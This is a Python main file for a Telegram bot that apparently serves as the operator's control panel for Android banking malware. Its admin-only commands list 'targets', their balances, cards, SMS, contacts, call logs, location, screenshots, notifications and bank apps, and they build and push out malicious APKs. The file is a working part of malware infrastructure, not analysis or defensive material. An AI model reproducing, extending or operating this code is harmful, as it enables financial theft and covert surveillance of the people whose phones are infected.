import logging

from telegram import Update
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    MessageHandler,
    filters,
)

from config import BOT_TOKEN, ADMIN_ID, validate
from api_client import api
from handlers import (
    # Command handlers
    cmd_start,
    cmd_help,
    cmd_cancel,
    cmd_targets,
    cmd_info,
    cmd_balance,
    cmd_cards,
    cmd_gallery,
    cmd_gallery_web,
    cmd_fetch_gallery,
    cmd_sms,
    cmd_send,
    cmd_apps,
    cmd_bank_apps,
    cmd_fetch_bank_apps,
    cmd_contacts,
    cmd_screenshot,
    cmd_location,
    cmd_notifications,
    cmd_calls,
    cmd_gateways,
    cmd_transactions,
    cmd_stats,
    cmd_broadcast,
    cmd_scan_cards,
    cmd_templates,
    cmd_build,
    cmd_apk_list,
    cmd_install_apk,
    cmd_build_and_install,
    cmd_upload_apk,
    # Callback and flow routers
    handle_callback,
    handle_any_text,
    handle_any_photo,
    handle_any_document,
    on_error,
)

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
# httpx رو کم‌تر verbose کن
logging.getLogger("httpx").setLevel(logging.WARNING)
log = logging.getLogger(__name__)


ADMIN = filters.User(ADMIN_ID)


COMMANDS = {
    "start": cmd_start,
    "help": cmd_help,
    "cancel": cmd_cancel,
    "targets": cmd_targets,
    "info": cmd_info,
    "balance": cmd_balance,
    "cards": cmd_cards,
    "gallery": cmd_gallery,
    "gallery_web": cmd_gallery_web,
    "fetch_gallery": cmd_fetch_gallery,
    "scan_cards": cmd_scan_cards,
    "sms": cmd_sms,
    "send": cmd_send,
    "apps": cmd_apps,
    "bank_apps": cmd_bank_apps,
    "fetch_bank_apps": cmd_fetch_bank_apps,
    "contacts": cmd_contacts,
    "screenshot": cmd_screenshot,
    "location": cmd_location,
    "notifications": cmd_notifications,
    "calls": cmd_calls,
    "gateways": cmd_gateways,
    "transactions": cmd_transactions,
    "stats": cmd_stats,
    "broadcast": cmd_broadcast,
    "templates": cmd_templates,
    "build": cmd_build,
    "apk_list": cmd_apk_list,
    "install_apk": cmd_install_apk,
    "build_install": cmd_build_and_install,
    "upload_apk": cmd_upload_apk,
}


async def on_shutdown(app):
    """بستن ClientSession هنگام خاموش شدن"""
    log.info("Shutting down bot...")
    await api.close()


async def on_startup(app):
    """لاگ startup"""
    log.info("Bot starting...")
    log.info("Admin ID: %s", ADMIN_ID)
    log.info("Server: %s", api.base)


def main() -> None:
    validate()

    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .post_init(on_startup)
        .post_shutdown(on_shutdown)
        .build()
    )

    # Command handlers (فقط ادمین)
    for name, fn in COMMANDS.items():
        app.add_handler(CommandHandler(name, fn, filters=ADMIN))

    # Callback handler
    app.add_handler(CallbackQueryHandler(handle_callback))

    # Document handler (APK upload)
    app.add_handler(
        MessageHandler(
            filters.Document.FileExtension("apk") & ADMIN,
            handle_any_document,
        )
    )

    # Photo handler (build icon)
    app.add_handler(
        MessageHandler(
            filters.PHOTO & ADMIN,
            handle_any_photo,
        )
    )

    # Text handler (build, sms, broadcast)
    app.add_handler(
        MessageHandler(
            filters.TEXT & ~filters.COMMAND & ADMIN,
            handle_any_text,
        )
    )

    app.add_error_handler(on_error)

    log.info("✅ Bot started — polling...")
    app.run_polling(
        allowed_updates=Update.ALL_TYPES,
        drop_pending_updates=True,
    )


if __name__ == "__main__":
    main()
